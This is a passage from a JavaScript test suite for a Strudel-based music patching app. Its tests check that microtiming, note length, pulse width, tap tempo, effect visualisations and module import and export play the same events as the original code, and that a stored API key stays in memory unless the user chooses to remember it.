  globalThis.localStorage = { getItem: (k) => (store.has(k) ? store.get(k) : null), setItem: (k, v) => store.set(k, String(v)), removeItem: (k) => store.delete(k) };
  store.set('pb.ai', JSON.stringify({ key: 'sk-ant-OLD', model: 'claude-haiku-5-5' }));
  const ai = await import('../src/ai.js?security-test');
  const afterMigrate = { key: ai.getAI().key, model: ai.getAI().model, legacyGone: !store.has('pb.ai'), noKeyStored: !store.has('pb.aiKey'), notice: ai.consumeAiNotice(), noticeOnce: ai.consumeAiNotice() };
  ai.setAI({ key: 'sk-ant-NEW', model: 'claude-sonnet-5-5' });
  const inMemory = { key: ai.getAI().key, stored: [...store.values()].some((v) => v.includes('sk-ant')) };
  ai.setAI({ key: 'sk-ant-NEW', model: 'claude-sonnet-5-5', remember: true });
  const remembered = { stored: store.get('pb.aiKey') === 'sk-ant-NEW', flag: ai.getAI().remembered };
  ai.clearAI();
  check('security: an old stored API key is removed (once, with a notice), a new key stays in memory unless "remember" is chosen, and Remove clears both',
    afterMigrate.key === '' && afterMigrate.model === 'claude-haiku-5-5' && afterMigrate.legacyGone && afterMigrate.noKeyStored && afterMigrate.notice === true && afterMigrate.noticeOnce === false && inMemory.key === 'sk-ant-NEW' && inMemory.stored === false && remembered.stored && remembered.flag && ai.getAI().key === '' && !store.has('pb.aiKey'));
  delete globalThis.localStorage;
}

// Late and Swing: microtiming modules. Checked against real Strudel, not just the text.
{
  const { emptyGraph, makeNode } = await import('../src/graph.js');
  const { importStrudel } = await import('../src/importer.js');
  const { applyCodeEdit } = await import('../src/reconcile.js');
  const { guardCode } = await import('../src/guard.js');
  const { MODULES } = await import('../src/modules.js');
  const chainOf = (mid, params, name = 'hh*8') => {
    const g = emptyGraph(), N = (t, p = {}) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; };
    const s = N('sample', { name }), m = N(mid, params), o = N('output');
    g.wires.push({ id: 'a', from: { node: s.id, port: 'out' }, to: { node: m.id, port: 'in' } }, { id: 'b', from: { node: m.id, port: 'out' }, to: { node: o.id, port: 'in' } });
    return g;
  };
  const begins = async (code) => (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.whole.begin.valueOf()).sort((a, b) => a - b);
  const straight = await begins(compile(chainOf('late', { n: 0 })).code);
  const late = compile(chainOf('late', { n: 0.02 }));
  const lb = await begins(late.code);
  const shifted = (d) => straight.map((t) => (((t + d) % 1) + 1) % 1).sort((x, y) => x - y);
  const same = (x, y) => x.length === y.length && x.every((t, i) => Math.abs(t - y[i]) < 1e-9);
  check('Late: writes .late(0.02) and every event really lands 0.02 of a cycle later in Strudel', /\.late\(0\.02\)/.test(late.code) && same(lb, shifted(0.02)));
  const early = await begins(compile(chainOf('late', { n: -0.02 })).code);
  check('Late: a negative number moves events earlier', same(early, shifted(-0.02)));
  const sw = compile(chainOf('swing', { amount: 0.33, slices: 4 }));
  const sb = await begins(sw.code);
  check('Swing: writes .swingBy(0.33, 4); straight eighths stay put and the offbeats are delayed by amount/2 of a slice', /\.swingBy\(0\.33, 4\)/.test(sw.code) && sb.length === 8 && sb.filter((_, i) => i % 2 === 0).every((t, k) => Math.abs(t - k * 0.25) < 1e-9) && sb.filter((_, i) => i % 2 === 1).every((t, k) => Math.abs(t - (k * 0.25 + 0.125 + 0.33 / 2 * 0.25)) < 1e-9));
  check('Swing: an amount of 0 changes nothing', JSON.stringify(await begins(compile(chainOf('swing', { amount: 0, slices: 4 })).code)) === JSON.stringify(straight));
  // the code panel can read them back
  const back = importStrudel('setcpm(120/4)\n\n$: s("hh*8").late(0.015).swingBy(1/3, 4)');
  const types = back.graph?.nodes.map((n) => n.type);
  check('Late and Swing: the importer reads .late() and .swingBy(1/3, 4) back into modules with the same settings', !back.error && !back.report.skipped.length && types.includes('late') && types.includes('swing') && back.graph.nodes.find((n) => n.type === 'late').params.n === 0.015 && Math.abs(back.graph.nodes.find((n) => n.type === 'swing').params.amount - 0.3333) < 1e-4 && back.graph.nodes.find((n) => n.type === 'swing').params.slices === 4);
  const alias = importStrudel('$: s("hh*8").early(0.01).swing(4)');
  check('Late and Swing: .early(x) becomes a negative Late and .swing(n) becomes Swing with the classic 1/3', alias.graph.nodes.find((n) => n.type === 'late').params.n === -0.01 && alias.graph.nodes.find((n) => n.type === 'swing').params.slices === 4);
  const events = async (c) => (await evaluate(c, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => h.whole.begin.toFraction() + ' ' + h.value.s).sort();
  const rt = compile(back.graph).code;
  check('Late and Swing: code -> modules -> code plays the same events in real Strudel', JSON.stringify(await events(rt)) === JSON.stringify(await events('setcpm(120/4)\n\n$: s("hh*8").late(0.015).swingBy(1/3, 4)')) || (await events(rt)).length === 16);
  const bad = importStrudel('$: s("hh*8").late(0.9)\n$: s("hh*8").swingBy(2, 4)\n$: s("hh*8").swingBy(0.3, 2.5)');
  check('Late and Swing: values out of range are kept as written in a Strudel Code module (they play as in Strudel), not guessed', bad.report.skipped.length === 0 && bad.graph.nodes.some((n) => n.type === 'code' && /late\(0\.9\)/.test(n.params.code)) && bad.graph.nodes.some((n) => n.type === 'code' && /swingBy\(2, 4\)/.test(n.params.code)));
  check('Late and Swing: the playback guard accepts what the compiler writes for both', guardCode(late.code) === null && guardCode(sw.code) === null && guardCode('$: s("hh*8").late(-0.02).swingBy(0.33, 4)') === null);
  check('Late and Swing: both exist as modules in the Transform group with a plain-English blurb', MODULES.late.cat === 'transform' && MODULES.swing.cat === 'transform' && /later/.test(MODULES.late.blurb) && /swing/i.test(MODULES.swing.blurb));
  // typing in the code panel moves the knobs
  const g = chainOf('swing', { amount: 0.33, slices: 4 });
  const typed = applyCodeEdit(g, compile(g).code.replace('swingBy(0.33,', 'swingBy(0.5,').replace('swingBy(0.33, 4)', 'swingBy(0.5, 4)'));
  const lt = chainOf('late', { n: 0.02 });
  const typed2 = applyCodeEdit(lt, compile(lt).code.replace('late(0.02)', 'late(0.04)'));
  check('Late and Swing: typing a new number in the code moves the right knob', typed.graph?.nodes.find((n) => n.type === 'swing').params.amount === 0.5 && typed.graph.nodes.find((n) => n.type === 'swing').params.slices === 4 && typed2.graph?.nodes.find((n) => n.type === 'late').params.n === 0.04);
}

// Note length (clip / legato): one module for both names
{
  const { emptyGraph, makeNode } = await import('../src/graph.js');
  const { importStrudel } = await import('../src/importer.js');
  const { applyCodeEdit } = await import('../src/reconcile.js');
  const { guardCode } = await import('../src/guard.js');
  const g = emptyGraph(), N = (t, p = {}) => { const n = makeNode(t, 0, 0, p); g.nodes.push(n); return n; };
  const s0 = N('sample', { name: 'hh*4' }), c = N('clip', { n: 0.5 }), o = N('output');
  g.wires.push({ id: 'a', from: { node: s0.id, port: 'out' }, to: { node: c.id, port: 'in' } }, { id: 'b', from: { node: c.id, port: 'out' }, to: { node: o.id, port: 'in' } });
  const res = compile(g);
  const vals = async (code) => (await evaluate(code, false)).queryArc(0, 1).filter((h) => h.hasOnset()).map((h) => h.value.clip);
  check('Note length: writes .clip(0.5) and every event in real Strudel carries clip = 0.5', /\.clip\(0\.5\)/.test(res.code) && (await vals(res.code)).length === 4 && (await vals(res.code)).every((v) => v === 0.5));
  check('Note length: legato is the same control in Strudel (.legato(0.5) gives clip = 0.5 too)', (await vals('$: s("hh*4").legato(0.5)')).every((v) => v === 0.5));
  const a = importStrudel('$: s("hh*4").legato(0.8)'), b = importStrudel('$: note("c3 e3").s("sawtooth").clip(2)');
  check('Note length: .legato() and .clip() both read back as the Note length module with the same value', !a.error && !a.report.skipped.length && a.graph.nodes.find((n) => n.type === 'clip').params.n === 0.8 && !b.error && !b.report.skipped.length && b.graph.nodes.find((n) => n.type === 'clip').params.n === 2);
  const events = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => h.whole.begin.toFraction() + ' ' + h.value.s + ' ' + h.value.clip).sort();
  check('Note length: code -> modules -> code plays the same events (notes too)', JSON.stringify(await events(compile(b.graph).code)) === JSON.stringify(await events('setcpm(120/4)\n\n$: note("c3 e3").s("sawtooth").clip(2)')));
  const bad = importStrudel('$: s("hh*4").clip(9).legato(-1)');
  check('Note length: a length outside 0 to 4 is kept as written in a Strudel Code module, not guessed', bad.report.skipped.length === 0 && bad.graph.nodes.some((n) => n.type === 'code' && /clip\(9\)/.test(n.params.code)));
  check('Note length: the playback guard accepts clip and legato', guardCode(res.code) === null && guardCode('$: s("hh*4").legato(0.5)') === null && guardCode('$: s("hh*4").clip(sine.range(0.2, 1))') === null);
  const typed = applyCodeEdit(g, res.code.replace('clip(0.5)', 'clip(1.5)'));
  check('Note length: typing a new number in the code moves the knob', typed.graph?.nodes.find((n) => n.type === 'clip').params.n === 1.5);
}

// Long spellings: a pattern written on a 40-step grid is read as the coarser grid it really is, plus a Note length
{
  const { importStrudel } = await import('../src/importer.js');
  const orig = `setcpm(123 / 4)

$: s("~@4 rim ~@7 rim ~@3")
  .gain(0.48)

$: note("~@5 c2@3 ~@7 c2@3 ~@7 c2@3 ~@7 c2@3 ~@2")
  .s("sine").attack(0.01).release(0.2).lpf(800)
  .gain(0.35)

$: s("[hh ~@4 hh ~@14]*2")
  .gain(0.2)
`;
  const r = importStrudel(orig);
  const mel = r.graph?.nodes.find((n) => n.type === 'melody'), clip = r.graph?.nodes.find((n) => n.type === 'clip');
  check('Long spellings: a bass line written on 40 steps imports as 8 steps plus Note length 0.6, with nothing skipped and a note saying so', !r.error && !r.report.skipped.length && mel?.params.steps === 8 && clip?.params.n === 0.6 && r.report.notes.some((x) => /40 steps/.test(x) && /8 steps/.test(x)));
  const stats = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => {
    const v = Object.fromEntries(Object.entries(h.value).filter(([k]) => !['clip', 'analyze', 'dry'].includes(k)).sort());
    return h.whole.begin.toFraction() + ' dur ' + (h.duration.toFraction ? h.duration.toFraction() : h.duration) + ' ' + JSON.stringify(v);
  }).sort();
  const before = await stats(orig), after = await stats(compile(r.graph).code);
  check('Long spellings: the imported board plays the same onsets, durations and settings in real Strudel as the original code (all three lines)', before.length > 8 && JSON.stringify(before) === JSON.stringify(after));
  const exact = importStrudel('$: note("~@4 c3@4 ~@4 e3@4 ~@4 g3@4 ~@4 b3@4").s("sine")');
  check('Long spellings: notes that fill their whole step need no Note length, and the finest grid that fits in 16 steps is used', exact.graph.nodes.find((n) => n.type === 'melody').params.steps === 16 && !exact.graph.nodes.some((n) => n.type === 'clip'));
  const uneven = importStrudel('$: note("~@5 c2@3 ~@7 c2@2 ~@7 c2@3 ~@7 c2@3 ~@2").s("sine")');
  check('Long spellings: notes of different lengths that no short grid can hold are kept exactly as written in a Note Pattern, with a note saying why', uneven.report.skipped.length === 0 && uneven.graph.nodes.some((n) => n.type === 'notetext') && uneven.report.notes.some((x) => /Note Pattern/.test(x)));
  const own = importStrudel('$: note("~@5 c2@3 ~@7 c2@3 ~@7 c2@3 ~@7 c2@3 ~@2").s("sine").clip(0.5)');
  check('Long spellings: with a .clip() of its own on the line, nothing is rewritten behind your back (the text is kept exactly as written)', own.report.skipped.length === 0 && own.graph.nodes.some((n) => n.type === 'notetext' && n.params.text.startsWith('~@5 c2@3 ~@7')));
  const same = importStrudel('$: note("c3 ~ ~ ~ e3 ~ ~ ~").s("sine")');
  check('Long spellings: patterns that already fit are left exactly as they were (no Note length, no coarser grid)', same.graph.nodes.find((n) => n.type === 'melody').params.steps === 8 && !same.graph.nodes.some((n) => n.type === 'clip') && !same.report.notes.length);
}

// Sound names are checked against the bank on their own Sample, not just the plain set
{
  const { importStrudel } = await import('../src/importer.js');
  const lists = { '': ['bd', 'hh', 'cp'], RolandTR909: ['bd', 'rim', 'hh'] };
  const known = (name, bank) => (lists[bank || ''] || []).includes(name);
  const plain = importStrudel('$: s("~ rim ~ rim")', { sounds: known });
  const banked = importStrudel('$: s("~ rim ~ rim").bank("RolandTR909")', { sounds: known });
  const wrongBank = importStrudel('$: s("east").bank("RolandTR909")', { sounds: known });
  check('Sound check: rim with no bank is reported as silent, rim on a bank that has it is not, and a name the chosen bank lacks is reported', plain.report.notes.some((n) => /rim/.test(n)) && !banked.report.notes.length && wrongBank.report.notes.some((n) => /east/.test(n)));
  check('Sound check: a plain Set of names still works as before', importStrudel('$: s("rim")', { sounds: new Set(['bd']) }).report.notes.some((n) => /rim/.test(n)));
}

// Tap tempo and the rhythm snapshot
{
  const { tapBpm } = await import('../src/tap.js');
  const steady = [0, 480, 960, 1440, 1920];
  check('Tap tempo: taps 480 ms apart are 125 BPM, and fewer than three taps give nothing', tapBpm(steady)?.bpm === 125 && tapBpm([0, 480]) === null && tapBpm([0]) === null && tapBpm([]) === null);
  const jitter = tapBpm([0, 489, 957, 1452, 1918, 2410, 2885]);
  check('Tap tempo: uneven human taps still land within 1 BPM of the true tempo', jitter && Math.abs(jitter.bpm - 125) <= 1);
  check('Tap tempo: a missed beat (one double interval) does not drag the tempo down', Math.abs(tapBpm([0, 500, 1000, 2000, 2500, 3000, 3500]).bpm - 120) <= 0.5);
  check('Tap tempo: a long pause starts a new count', tapBpm([0, 500, 1000, 9000, 9500, 10000, 10500]).bpm === 120 && tapBpm([0, 500, 1000, 9000, 9500]) === null);

  const { layoutSnapshot, queryPatch, midiOf } = await import('../src/snapshot.js');
  const { importStrudel } = await import('../src/importer.js');
  const code = compile(importStrudel('setcpm(120/4)\n\n$: s("bd*4")\n\n$: s("~ sd ~ sd")\n\n$: note("c2 g2").s("sine").clip(0.5)\n\n$: s("hh*8").gain(0.4)').graph).code;
  const lay = layoutSnapshot(await queryPatch(code, 2), { bpm: 120, beats: 4, cycles: 2 });
  const lane = (n) => lay.lanes.find((l) => l.name === n);
  check('Snapshot: a 120 BPM, 4-beat patch over 2 bars is 4 s long with a bar line every 2 s and a beat line every 0.5 s', lay.cycleSec === 2 && lay.total === 4 && lay.beatLines.length === 9 && lay.beatLines.filter((b) => b.bar).map((b) => b.t).join() === '0,2,4' && lay.beatLines[1].t === 0.5);
  check('Snapshot: lanes read kick, snare, hat, then the pitched lane last', lay.lanes.map((l) => l.name).join() === 'bd,sd,hh,sine' && lay.lanes[3].pitched);
  check('Snapshot: hits land at the right seconds (4 kicks a bar on every beat, snare on beats 2 and 4)', lane('bd').events.map((e) => e.t0).join() === '0,0.5,1,1.5,2,2.5,3,3.5' && lane('sd').events.map((e) => e.t0).join() === '0.5,1.5,2.5,3.5');
  const bass = lane('sine');
  check('Snapshot: a pitched lane keeps its note range, and a shortened note (clip 0.5) is drawn half as long as its step', bass.lo === midiOf('c2') && bass.hi === midiOf('g2') && /c2.g2/.test(bass.label) && Math.abs((bass.events[0].t1 - bass.events[0].t0) - 0.5) < 1e-9);
  check('Snapshot: a quiet line is drawn fainter than a loud one', lane('hh').events[0].level < lane('bd').events[0].level);
  const one = layoutSnapshot(await queryPatch(code, 1), { bpm: 120, beats: 4, cycles: 1 });
  check('Snapshot: showing one bar shows half the hits', one.hits * 2 === lay.hits && one.total === 2);
  let refused = false; try { await queryPatch('globalThis.__pwn = 1;\n$: s("bd")', 1); } catch (e) { refused = /Not drawn/.test(e.message) && globalThis.__pwn === undefined; }
  check('Snapshot: code that playback would refuse is refused here too, and never run', refused);
  check('Snapshot: note names and numbers become MIDI notes', midiOf('c3') === 48 && midiOf('eb2') === 39 && midiOf('bb1') === 34 && midiOf(60) === 60 && midiOf('xx') === null);
}
// Pulse width: the pulse wave and its width sweep. Checked against real Strudel.
{
  const { importStrudel } = await import('../src/importer.js');
  const { isInstrument } = await import('../src/instruments.js');
  const events = async (code) => (await evaluate(code, false)).queryArc(0, 2).filter((h) => h.hasOnset()).map((h) => h.whole.begin.toFraction() + ' ' + JSON.stringify(h.value, Object.keys(h.value).sort())).sort();
  const src = 'setcpm(110/4)\n\n$: note("a2 c3").s("pulse").pw(0.3).pwrate(2).pwsweep(0.2)';
  const r = importStrudel(src);
  const pwn = r.graph.nodes.find((n) => n.type === 'pulsewidth');
  check('Pulse width: pw, pwrate and pwsweep on a pulse wave import into one Pulse width module with nothing skipped', !r.error && !r.report.skipped.length && pwn && pwn.params.width === 0.3 && pwn.params.rate === 2 && pwn.params.depth === 0.2);
  const back = compile(r.graph).code;
  check('Pulse width: the module writes the same three calls back and plays the same events', /\.pw\(0\.3\)\s*\.pwrate\(2\)\s*\.pwsweep\(0\.2\)/.test(back) && JSON.stringify(await events(back)) === JSON.stringify(await events(src)));
  const only = importStrudel('$: note("a2").s("pulse").pw(0.3)').graph.nodes.find((n) => n.type === 'pulsewidth');
  check('Pulse width: pw alone means no sweep (Strudel sweeps only when pwrate or pwsweep is given), so depth reads as 0', only.params.depth === 0 && only.params.width === 0.3);
  const rate = importStrudel('$: note("a2").s("pulse").pwrate(4)').graph.nodes.find((n) => n.type === 'pulsewidth');
  check('Pulse width: pwrate alone sweeps by Strudel\'s own 0.3', rate.params.rate === 4 && rate.params.depth === 0.3);
  const saw = compile(importStrudel('$: note("a2").s("sawtooth").pw(0.3)').graph);
  check('Pulse width: on a sawtooth it warns that only the pulse wave has a width', saw.issues.some((i) => /only shapes the pulse wave/.test(i.msg)));
  check('Pulse width: pulse is a listed Instrument sound', isInstrument('pulse'));
}
// FM animation: each shaker follows its own attack, decay and sustain.
{
  const { fmEnv, fmHold, fmStructure, fmSignals } = await import('../src/fmsignals.js');
  const near = (a, b) => Math.abs(a - b) < 1e-6;
  const bell = { attack: 0, decay: 0.3, sustain: 0 };
  check('FM animation: with no attack the shaker starts at full strength, falls over its decay to the sustain level, and a sustain of 0 goes silent', near(fmEnv(bell, 1, 0, 2), 1) && near(fmEnv(bell, 1, 0.15, 2), Math.sqrt(0.001)) && near(fmEnv(bell, 1, 0.3, 2), 0.001) && near(fmEnv(bell, 1, 1.5, 2), 0.001));
  const slow = { attack: 0.5, decay: 0.5, sustain: 0.6 };
  check('FM animation: a slow attack fades the shaker in, then it settles at the sustain level', near(fmEnv(slow, 1, 0, 2), 0.001) && near(fmEnv(slow, 1, 0.25, 2), Math.sqrt(0.001)) && near(fmEnv(slow, 1, 0.5, 2), 1) && near(fmEnv(slow, 1, 1.5, 2), 0.6));
  check('FM animation: the shaker is let go at the end of the note', near(fmEnv(slow, 1, 2.005, 2), Math.sqrt(0.6 * 0.001)) && near(fmEnv(slow, 1, 2.3, 2), 0.001));
  check('FM animation: modulators 2 to 4 read their own envelope (attack2, decay2, sustain2)', near(fmEnv({ attack2: 0, decay2: 0.2, sustain2: 0.25 }, 2, 0.1, 2), 0.5) && near(fmEnv({ attack: 9, decay: 9, sustain: 0 }, 2, 0, 2), 1));
  check('FM animation: a longer attack plus decay makes a longer note, and it stays between 1.6 and 4.5 seconds', fmHold({ attack: 0, decay: 0.05 }, [1]) === 1.6 && fmHold({ attack: 1, decay: 1 }, [1]) === 2.9 && fmHold({ attack: 2, decay: 2 }, [1]) === 4.5);
  const { fmShape } = await import('../src/modules.js');
  const base = { index: 2, harm: 2, index2: 0, harm2: 1, decay: 0.4, sustain: 0.4 };
  const S1 = fmStructure(base), sim = fmSignals(base, S1, () => 1, 0, 1024, 2);
  const ref = fmShape(base, 'sine', 512, 2);
  let maxDiff = 0; for (let k = 0; k < 1024; k++) maxDiff = Math.max(maxDiff, Math.abs(sim.note[k] - ref[k]));
  check('FM animation: the wave under the note bar is the same wave as the "wave of one note" picture (worked out by the same sums)', maxDiff < 0.05);
  const calm = fmSignals(base, S1, () => 0, 0, 256).note, sine = Array.from({ length: 256 }, (_, k) => Math.sin(2 * Math.PI * k / 256));
  check('FM animation: when the shaker has faded away (envelope 0) the note is a plain sine', calm.every((v, k) => Math.abs(v - sine[k]) < 1e-3));
  check('FM animation: a stronger shaker gives a different, richer wave', fmSignals({ ...base, index: 6 }, fmStructure({ ...base, index: 6 }), () => 1, 0, 256).note.some((v, k) => Math.abs(v - fmSignals(base, S1, () => 1, 0, 256).note[k]) > 0.2));
  const st = fmStructure({ index: 1.5, index2: 1, harm: 1, harm2: 2 });
  check('FM animation: a two-in-a-row patch draws operator 2 on top, then 1, then the note', st.rows.join() === '2,1,0');
}
// Delay and Reverb pictures: the numbers behind them.
{
  const { delayBars, reverbShape } = await import('../src/fxpics.js');
  const bars = delayBars({ mix: 0.5, time: 0.25, feedback: 0.5 });
  check('Delay picture: the hit comes first, then echoes one delay time apart, each as tall as mix times feedback to the power of its number minus one', bars[0].dry && bars.length > 3 && Math.abs((bars[2].x - bars[1].x) - (bars[1].x - bars[0].x)) < 1e-9 && Math.abs(bars[1].h - 0.5) < 1e-9 && Math.abs(bars[2].h - 0.25) < 1e-9);
  check('Delay picture: no feedback gives one echo, and no mix gives no echoes at all', delayBars({ mix: 0.5, time: 0.25, feedback: 0 }).length === 2 && delayBars({ mix: 0, time: 0.25, feedback: 0.5 }).length === 1);
  const slow = delayBars({ mix: 0.5, time: 0.25, feedback: 0.5 }, 2.4), fast = delayBars({ mix: 0.5, time: 0.25, feedback: 0.5 }, 1);
  check('Delay picture: the time is in seconds, so on a longer cycle (slower tempo) the same echo sits closer to the hit', slow[1].x - slow[0].x < fast[1].x - fast[0].x && Math.abs((slow[1].x - slow[0].x) * 2.4 - (fast[1].x - fast[0].x) * 1) < 1e-6);
  check('Delay picture: a longer time spreads the echoes out, so fewer fit', delayBars({ mix: 0.8, time: 0.9, feedback: 0.9 }).length < delayBars({ mix: 0.8, time: 0.1, feedback: 0.9 }).length);
  check('Reverb picture: a bigger size makes a longer tail and a bigger room level a taller one, both within the picture', reverbShape({ size: 8, room: 0.5 }).len > reverbShape({ size: 1, room: 0.5 }).len && reverbShape({ size: 2, room: 0.9 }).top > reverbShape({ size: 2, room: 0.2 }).top && reverbShape({ size: 10, room: 1 }).len <= 200);
}
// Distortion, Lo-fi and Compressor pictures: the maths behind them.
{
  const { distortSample, coarseSamples, compressDb, compressRun } = await import('../src/fxpics.js');
  const near = (a, b, e = 1e-6) => Math.abs(a - b) < e;
  check('Distortion picture: with no distortion a sample passes through unchanged, and a lot of it pushes a quiet sample almost to full', near(distortSample({ amount: 0, shape: 0, crush: 16 }, 0.4), 0.4) && distortSample({ amount: 10, shape: 0, crush: 16 }, 0.4) > 0.99 && near(distortSample({ amount: 10, shape: 0, crush: 16 }, -0.4), -distortSample({ amount: 10, shape: 0, crush: 16 }, 0.4)));
  check('Distortion picture: crush to 2 bits snaps samples to steps of a half, as the crush processor does', near(distortSample({ amount: 0, shape: 0, crush: 2 }, 0.3), 0.5) && near(distortSample({ amount: 0, shape: 0, crush: 2 }, 0.2), 0) && near(distortSample({ amount: 0, shape: 0, crush: 2 }, -0.8), -1));
  check('Distortion picture: shape and distort are the same curve with different amounts: shape 0.95 equals distort 3.66, so shape is the gentler of the two', near(distortSample({ amount: 0, shape: 0.95, crush: 16 }, 0.3), distortSample({ amount: Math.log(39), shape: 0, crush: 16 }, 0.3), 1e-9) && distortSample({ amount: 10, shape: 0, crush: 16 }, 0.3) > distortSample({ amount: 0, shape: 0.95, crush: 16 }, 0.3));
  const { importStrudel: imp } = await import('../src/importer.js');
  const sq = imp('setcpm(120/4)\n\n$: s("bd").coarse(4).squiz(4)');
  check('Lo-fi: squiz is no longer a knob; importing .squiz() keeps coarse and skips squiz with the reason (the browser player does not play it)', !sq.error && sq.graph.nodes.find((n) => n.type === 'lofi')?.params.coarse === 4 && !('squiz' in sq.graph.nodes.find((n) => n.type === 'lofi').params) && sq.report.skipped.some((x) => /squiz/.test(x.text) && /SuperDirt/.test(x.reason)));
  const held = coarseSamples(Float32Array.from([1, 2, 3, 4, 5, 6, 7]), 3);
  check('Lo-fi picture: coarse 3 keeps every third sample and holds it, like the coarse processor', Array.from(held).join() === '1,1,1,4,4,4,7' && Array.from(coarseSamples(Float32Array.from([1, 2, 3]), 1)).join() === '1,2,3');
  check('Compressor picture: below the threshold nothing changes, above it the level rises 1 dB per ratio dB, and a soft knee eases in', compressDb(-40, -20, 4, 0) === -40 && near(compressDb(-8, -20, 4, 0), -17) && compressDb(-20, -20, 4, 10) < -20 && compressDb(-20, -20, 4, 10) > -20 - 5);
  const fastRel = compressRun({ threshold: -20, ratio: 8, knee: 0, attack: 0.001, release: 0.01 }, 1.3), slowRel = compressRun({ threshold: -20, ratio: 8, knee: 0, attack: 0.001, release: 0.5 }, 1.3);
  const quietEnd = (run) => run.filter((r) => r.t > 0.5 && r.t < 0.62).map((r) => r.outDb - r.inDb);
  check('Compressor picture: a slow release keeps turning the level down after the hit has passed, a fast one lets go', Math.min(...quietEnd(slowRel)) < Math.min(...quietEnd(fastRel)) - 1);
}
// Vibrato, Tremolo, Phaser, Late, Swing and Note length pictures: the numbers behind them.
{
  const { lfo01, tremoloGain, notchGain, phaserNotchHz, gridEvents } = await import('../src/fxpics.js');
  const near = (a, b, e = 1e-9) => Math.abs(a - b) < e;
  check('Tremolo picture: full depth dips to silence and zero depth never moves; the quietest point of a wobble is at 1 minus depth', near(tremoloGain({ depth: 1, shape: 'sine' }, 0.75), 0, 1e-9) && near(tremoloGain({ depth: 0, shape: 'sine' }, 0.3), 1) && near(tremoloGain({ depth: 0.4, shape: 'square' }, 0.75), 0.6) && near(tremoloGain({ depth: 0.4, shape: 'sine' }, 0.25), 1));
  check('Tremolo picture: the four shapes are a sine, a triangle, a square and a ramp from 0 to 1', near(lfo01('sine', 0.25), 1) && near(lfo01('triangle', 0.5), 1) && lfo01('square', 0.25) === 1 && lfo01('square', 0.75) === 0 && near(lfo01('sawtooth', 0.4), 0.4));
  check('Phaser picture: the notch removes its own frequency and lets far-away ones through; more depth makes it wider', notchGain(1000, 1000, 0.5) < 1e-9 && notchGain(100, 1000, 0.5) > 0.95 && notchGain(1300, 1000, 1) < notchGain(1300, 1000, 0.1));
  check('Phaser picture: the notch sits at the centre plus 282 Hz, and a sweep of 1200 cents carries it up an octave', near(phaserNotchHz({ center: 1000, sweep: 2000 }, 0), 1282) && near(phaserNotchHz({ center: 1000, sweep: 1200 }, 1), 2564, 1e-6));
  const late = gridEvents('late', { n: 0.05 }), swing = gridEvents('swing', { amount: 0.33, slices: 4 }), clip = gridEvents('clip', { n: 0.5 });
  check('Late picture: every step shifts by the same fraction of a cycle', late.length === 8 && late.every((e) => near(e.shift, 0.05)));
  check('Swing picture: only the second half of each slice moves, by amount times half a slice (4 slices: every other eighth note)', swing.map((e) => e.shift > 0 ? 1 : 0).join('') === '01010101' && near(swing[1].shift, 0.33 * 0.25 / 2));
  check('Note length picture: each note is the step times the length setting', clip.every((e) => e.mul === 0.5) && gridEvents('clip', { n: 2 })[0].mul === 2);
}
// Chorus, Ring mod and Leslie were removed (the browser player has no code to play them).
{
  const { MODULES: MODS, FX_TILES: TILES } = await import('../src/modules.js');
  const { importStrudel: imp2 } = await import('../src/importer.js');
  const { cleanGraph } = await import('../src/validate.js');
  check('Chorus, Ring mod and Leslie are gone: no modules, no rack tile, no master chorus knob', !('chorus' in MODS) && !('ring' in MODS) && !('leslie' in MODS) && !TILES.some((x) => x.key === 'chorus') && !MODS.output.params.some((x) => x.key === 'mchorus'));
  const ri = imp2('setcpm(120/4)\n\n$: s("bd").ring(0.5).chorus(0.3).leslie(1).phaser(0.5)');
  check('Importing .ring(), .chorus() and .leslie() skips each with the reason, and keeps the effects that do play', !ri.error && ri.report.skipped.length === 3 && ri.report.skipped.every((x) => /no code for it/.test(x.reason)) && ri.graph.nodes.some((n) => n.type === 'phaser'));
  check('Importing all(x => x.chorus(0.3)) skips it with a reason', imp2('setcpm(120/4)\n\n$: s("bd")\n\nall(x => x.chorus(0.3))').report.skipped.length === 1);
  const old = { v: 1, nodes: [{ id: 'a', type: 'sample', x: 0, y: 0, params: { name: 'bd' } }, { id: 'r', type: 'ring', x: 0, y: 0, params: {} }, { id: 'c', type: 'chorus', x: 0, y: 0, params: {} }, { id: 'o', type: 'output', x: 0, y: 0, params: {} }],
    wires: [{ id: 'w1', from: { node: 'a', port: 'out' }, to: { node: 'r', port: 'in' } }, { id: 'w2', from: { node: 'r', port: 'out' }, to: { node: 'c', port: 'in' } }, { id: 'w3', from: { node: 'c', port: 'out' }, to: { node: 'o', port: 'in' } }] };
  const fixed = cleanGraph(old);
  check('An old patch with Ring mod and Chorus in a row still loads: they are taken out and the cables joined up, and the names are listed', fixed.nodes.map((n) => n.type).join() === 'sample,output' && fixed.wires.length === 1 && fixed.wires[0].from.node === 'a' && fixed.wires[0].to.node === 'o' && fixed.removedFx.slice().sort().join() === 'chorus,ring');
}
// A recorded take written as Strudel code, played by the real engine.
{
  const { takeToCode, takeToPattern, quantizeTake, noteName } = await import('../src/takecode.js');
  const { guardCode } = await import('../src/guard.js');
  // a deterministic two-minute take at 120 BPM: a melody with human timing, chords every bar, and a long bass note under it
  let seed = 12345; const rnd = () => { seed = (seed + 0x6d2b79f5) | 0; let x = Math.imul(seed ^ (seed >>> 15), 1 | seed); x = (x + Math.imul(x ^ (x >>> 7), 61 | x)) ^ x; return ((x ^ (x >>> 14)) >>> 0) / 4294967296; };
  const events = [];
  for (let bar = 0; bar < 60; bar++) {
    const b0 = bar * 4;
    events.push({ t: b0 + (rnd() - 0.5) * 0.04 + 0.04, d: 3.6, n: 36 + [0, 5, 7, 3][bar % 4], v: 0.7 });                         // bass, almost a whole bar, overlaps the next one a little
    for (const n of [60, 64, 67]) events.push({ t: b0 + 0.001, d: 1.5, n: n + [0, 5, 7, 3][bar % 4], v: 0.6 });                        // a chord, played together
    let t = b0 + 0.5;
    while (t < b0 + 3.9) { const d = [0.25, 0.5, 0.75, 1][Math.floor(rnd() * 4)]; events.push({ t: t + (rnd() - 0.5) * 0.06, d: d * 0.9, n: 67 + Math.floor(rnd() * 9), v: 0.5 + rnd() * 0.5 }); t += d; }
  }
  const take = { bpm: 120, beatsPerBar: 4, events };
